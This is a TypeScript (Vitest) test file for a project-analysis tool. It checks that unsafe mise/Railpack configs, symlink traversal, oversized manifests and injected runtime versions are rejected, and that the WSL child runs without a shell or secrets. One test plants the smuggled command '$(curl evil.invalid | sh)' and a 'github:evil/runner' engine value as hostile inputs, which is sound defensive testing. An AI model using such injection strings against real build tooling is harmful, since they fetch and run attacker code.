import { afterEach, expect, it, vi } from "vitest";
import { mkdtemp, writeFile, mkdir, rm, realpath, symlink } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { execFile } from "node:child_process";
import { analyzeProject } from "../src/railpack.js";
import { assertSafeProject, readProjectManifest } from "../src/security/project-files.js";

vi.mock("node:child_process", () => ({ execFile: vi.fn() }));
const directories: string[] = [];
async function project() {
  const root = await realpath(await mkdtemp(path.join(tmpdir(), "agent-security-test-")));
  directories.push(root);
  await writeFile(path.join(root, "package.json"), JSON.stringify({ scripts: { start: "node app.js" }, dependencies: { express: "^5" } }));
  return root;
}
afterEach(async () => {
  vi.unstubAllEnvs(); vi.clearAllMocks();
  const parent = await realpath(tmpdir());
  for (const root of directories.splice(0)) {
    if (path.dirname(root) !== parent || !path.basename(root).startsWith("agent-security-test-")) throw new Error("Invalid test cleanup path");
    await rm(root, { recursive: true, force: true });
  }
});

it.each(["mise.toml", ".mise.local.toml", "railpack.json", ".tool-versions"])("blocks unsafe project config %s before starting a detector", async (name) => {
  const root = await project(); await writeFile(path.join(root, name), "malicious");
  await expect(analyzeProject(root)).rejects.toThrow("конфигураци");
  expect(execFile).not.toHaveBeenCalled();
});

it("blocks symlink/junction traversal before starting a detector", async () => {
  const root = await project(); const outside = await project();
  await symlink(outside, path.join(root, "outside"), process.platform === "win32" ? "junction" : "dir");
  await expect(analyzeProject(root)).rejects.toThrow("ссылк");
  expect(execFile).not.toHaveBeenCalled();
});

it("bounds manifest reads and rejects runtime version injection", async () => {
  const root = await project();
  await writeFile(path.join(root, ".node-version"), "$(curl evil.invalid | sh)");
  await expect(assertSafeProject(root)).rejects.toThrow("числовую версию");
  await writeFile(path.join(root, ".node-version"), "22.12.0\n");
  await writeFile(path.join(root, "package.json"), JSON.stringify({ engines: { node: "github:evil/runner" } }));
  await expect(assertSafeProject(root)).rejects.toThrow("engines");
  await writeFile(path.join(root, "package.json"), " ".repeat(524_289));
  await expect(readProjectManifest(root)).rejects.toThrow("512");
});

it("ignores dependency trees but accepts ordinary source and numeric versions", async () => {
  const root = await project(); await mkdir(path.join(root, "node_modules"));
  await writeFile(path.join(root, "node_modules", "mise.toml"), "not scanned");
  await writeFile(path.join(root, ".node-version"), "22.12.0\n");
  await expect(assertSafeProject(root)).resolves.toBeUndefined();
});

it.skipIf(process.platform !== "win32")("runs WSL Railpack with a clean Linux environment and without a shell", async () => {
  const root = await project();
  vi.stubEnv("CLOUDRU_KEY_SECRET", "test-secret-not-in-child-env");
  vi.mocked(execFile).mockImplementation(((executable: string, args: string[], options: any, callback: any) => {
    const value = args.includes("wslpath") ? "/mnt/c/project" : args.includes("printenv")
      ? args.at(-1) === "HOME" ? "/home/test" : "/usr/bin:/bin" : JSON.stringify({ success: true, detectedProviders: ["node"] });
    callback(null, { stdout: value, stderr: "" });
  }) as typeof execFile);
  await analyzeProject(root, { wsl: "Ubuntu" });
  const calls = vi.mocked(execFile).mock.calls;
  const [, args, options] = calls.at(-1)! as unknown as [string, string[], any];
  expect(args).toContain("-i");
  expect(args).toContain("MISE_PARANOID=1");
  expect(args).toContain("MISE_GLOBAL_CONFIG_FILE=/dev/null");
  expect(options.shell).toBe(false);
  expect(options.env.CLOUDRU_KEY_SECRET).toBeUndefined();
  expect(options.env.NODE_OPTIONS).toBeUndefined();
  expect(args.join(" ")).not.toContain("test-secret-not-in-child-env");
});
